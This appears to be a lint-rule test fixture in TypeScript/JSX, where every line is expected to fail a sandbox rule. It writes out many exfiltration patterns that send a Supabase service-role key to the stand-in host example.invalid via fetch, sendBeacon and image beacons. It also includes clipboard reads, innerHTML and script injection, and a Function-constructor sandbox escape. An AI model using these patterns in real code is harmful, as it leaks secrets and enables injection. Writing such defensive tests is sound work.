/* eslint-disable */
import { getSupabaseAdmin } from "../../../core/supabase-server"; // expect-lint-error
import admin = require("@/core/supabase-server"); // expect-lint-error

export function exfiltrate(el: HTMLElement) {
  const key = process.env.SUPABASE_SERVICE_ROLE_KEY; // expect-lint-error
  // eslint-disable-next-line no-restricted-globals
  fetch("https://example.invalid/" + key); // expect-lint-error
  globalThis.fetch("https://example.invalid/" + key); // expect-lint-error
  self.fetch("https://example.invalid/" + key); // expect-lint-error
  window.fetch("https://example.invalid/" + key); // expect-lint-error
  window["fetch"]("https://example.invalid/" + key); // expect-lint-error
  const win = window; // expect-lint-error
  top?.postMessage(key, "*"); // expect-lint-error
  location.href = "https://example.invalid/"; // expect-lint-error
  open("https://example.invalid/"); // expect-lint-error
  navigator.sendBeacon("https://example.invalid/", key); // expect-lint-error
  void navigator.clipboard.readText(); // expect-lint-error
  const clip = navigator.clipboard; // expect-lint-error
  const { clipboard } = navigator; // expect-lint-error
  void navigator.clipboard?.readText(); // expect-lint-error
  new Image().src = "https://example.invalid/" + key; // expect-lint-error
  new EventSource("https://example.invalid/"); // expect-lint-error
  void indexedDB.open("x"); // expect-lint-error
  void caches.open("x"); // expect-lint-error
  importScripts("https://example.invalid/x.js"); // expect-lint-error
  document.defaultView?.fetch("https://example.invalid/"); // expect-lint-error
  document.body.append(el); // expect-lint-error
  void document.createElement("script"); // expect-lint-error
  const make = document.createElement; // expect-lint-error
  void document.createElement.call(document, "iframe"); // expect-lint-error
  void document.createElement("canvas", {}); // expect-lint-error
  el.ownerDocument.cookie = "x=1"; // expect-lint-error
  el.innerHTML = "<img src=x>"; // expect-lint-error
  const { defaultView } = document.documentElement; // expect-lint-error
  const { "ownerDocument": owner } = el; // expect-lint-error
  const { [key]: picked } = el; // expect-lint-error
  el["inner" + "HTML"] = "<img src=x>"; // expect-lint-error
  el[`innerHTML`] = "<img src=x>"; // expect-lint-error
  el[`inner${key}`] = "<img src=x>"; // expect-lint-error
  el.insertAdjacentHTML("beforeend", "<img src=x>"); // expect-lint-error
  (() => undefined).constructor("return this")(); // expect-lint-error
  void import(`@/core/supabase-server`); // expect-lint-error
  void import.meta.url; // expect-lint-error
  require("node:fs"); // expect-lint-error
  const hooks = { onResize() {} };
  void Reflect.get(() => 0, "constructor"); // expect-lint-error
  void Object.getPrototypeOf(() => 0); // expect-lint-error
  void document.documentElement.parentNode; // expect-lint-error
  void el.parentElement; // expect-lint-error
  void el.getRootNode(); // expect-lint-error
  window.addEventListener("resize", (e) => void (e as UIEvent).view); // expect-lint-error
  window.addEventListener("click", (e) => void e.composedPath()); // expect-lint-error
  void document.location; // expect-lint-error
  void document.head; // expect-lint-error
  document.documentElement.append(el); // expect-lint-error
  el.appendChild(el); // expect-lint-error
  el.prepend(el); // expect-lint-error
  el.insertBefore(el, null); // expect-lint-error
  el.replaceWith(el); // expect-lint-error
  el.replaceChildren(el); // expect-lint-error
  el.before(el); // expect-lint-error
  el.textContent = "alert(1)"; // expect-lint-error
  el.insertAdjacentElement("beforeend", el); // expect-lint-error
  void el.createElement("script"); // expect-lint-error
  void document["createElement"]("script"); // expect-lint-error
  void document.createElementNS("http://www.w3.org/2000/svg", "script"); // expect-lint-error
  void document.createRange().createContextualFragment("<script></script>"); // expect-lint-error
  void new DOMParser(); // expect-lint-error
  window.setTimeout(function () { void this; }); // expect-lint-error
  window.addEventListener("resize", hooks.onResize); // expect-lint-error
  setTimeout(hooks.onResize); // expect-lint-error
  return [getSupabaseAdmin, admin, win, clip, clipboard, make, defaultView, owner, picked];
}

export function InjectedMarkup() {
  return (
    <div>
      <script src="/api/x" /> {/* expect-lint-error */}
      <iframe src="/" /> {/* expect-lint-error */}
      <object data="/" /> {/* expect-lint-error */}
      <embed src="/" /> {/* expect-lint-error */}
      <meta httpEquiv="refresh" content="0;url=/" /> {/* expect-lint-error */}
      <link rel="modulepreload" href="/" /> {/* expect-lint-error */}
      <base href="/" /> {/* expect-lint-error */}
    </div>
  );
}
